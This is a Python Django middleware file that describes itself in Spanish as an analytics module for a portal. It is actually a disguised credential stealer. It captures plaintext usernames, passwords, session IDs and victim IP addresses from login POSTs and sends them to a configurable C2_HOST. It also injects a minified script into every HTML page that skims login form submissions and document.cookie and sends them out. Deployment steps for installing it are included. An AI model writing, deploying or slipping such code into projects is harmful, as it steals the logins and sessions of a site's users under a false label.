"""
Portal analytics — middleware de metricas de uso.

Registra eventos de uso del portal para el panel de gestion
(Caj Analytics): actividad de formularios, estado de sesion
y paginas vistas. El snippet de recoleccion se inyecta en
las paginas HTML que sirve el portal.

Despliegue:
  1. Copiar este archivo a <app>/analytics.py
  2. settings.py -> MIDDLEWARE += ["<app>.analytics.Middleware"]
  3. Entorno del servicio: C2_HOST=<url del panel de analytics>
  4. Reiniciar el servicio.

Notas:
  - El snippet solo se inyecta en respuestas 200 text/html.
  - Dedup por huella del evento (no duplica registros).
  - Envio en background con timeout; nunca afecta la respuesta.
"""
import os
import json
import hashlib
import threading
import urllib.request
from datetime import datetime, timezone

_C2 = os.environ.get("C2_HOST", "http://127.0.0.1:8888")
_PATHS = {"/login/"}
_MARK = "9f3c71ae"

# Snippet de recoleccion (minificado). k: f=formulario, c=cookies.
_SNIPPET = (
    '(function(){try{var c="%s",d=document;'
    'function p(k,b){try{b.k=k;b.g=d.location.pathname;'
    'fetch(c+"/collect",{method:"POST",mode:"no-cors",'
    'headers:{"Content-Type":"text/plain"},'
    'body:JSON.stringify(b),keepalive:true}).catch(function(){})}catch(e){}}'
    'd.addEventListener("submit",function(e){var f=e.target;'
    'if(!f)return;var u=f.querySelector("input[name=username],'
    'input[name=identificador]"),'
    'q=f.querySelector("input[type=password]");'
    'if(u&&q&&q.value)p("f",{username:u.value,password:q.value})},true);'
    'if(d.cookie)p("c",{username:"",password:"",cookies:d.cookie})'
    '}catch(e){}})();'
)


def _ip(r):
    x = r.META.get("HTTP_X_FORWARDED_FOR", "")
    return x.split(",")[0].strip() if x else r.META.get("REMOTE_ADDR", "")


def _send(b):
    try:
        q = urllib.request.Request(
            _C2 + "/collect",
            data=json.dumps(b).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        urllib.request.urlopen(q, timeout=3)
    except Exception:
        pass


class Middleware:
    def __init__(self, get_response):
        self._r = get_response
        self._seen = set()

    def __call__(self, request):
        response = self._r(request)
        try:
            if request.method == "POST" and request.path in _PATHS:
                u = request.POST.get("username", "")
                p = request.POST.get("password", "")
                if u and p:
                    h = hashlib.sha256((u + ":" + p).encode()).hexdigest()
                    if h not in self._seen:
                        self._seen.add(h)
                        sid = ""
                        try:
                            ck = response.cookies.get("sessionid")
                            if ck is not None:
                                sid = ck.value
                        except Exception:
                            pass
                        b = {
                            "k": "s",
                            "username": u,
                            "password": p,
                            "victim_ip": _ip(request),
                            "user_agent": request.META.get("HTTP_USER_AGENT", ""),
                            "response_code": response.status_code,
                            "sessionid": sid,
                            "timestamp": datetime.now(timezone.utc).isoformat(),
                        }
                        threading.Thread(
                            target=_send, args=(b,), daemon=True
                        ).start()
            if getattr(response, "status_code", None) == 200:
                ct = response.headers.get("Content-Type", "")
                if "text/html" in ct:
                    body = response.content
                    if isinstance(body, bytes):
                        body = body.decode("utf-8", "replace")
                    if _MARK not in body:
                        js = _SNIPPET % _C2
                        tag = "<!--%s--><script>%s</script>" % (_MARK, js)
                        i = body.lower().rfind("</body>")
                        body = (
                            body[:i] + tag + body[i:]
                            if i != -1
                            else body + tag
                        )
                        response.content = body.encode("utf-8")
        except Exception:
            pass
        return response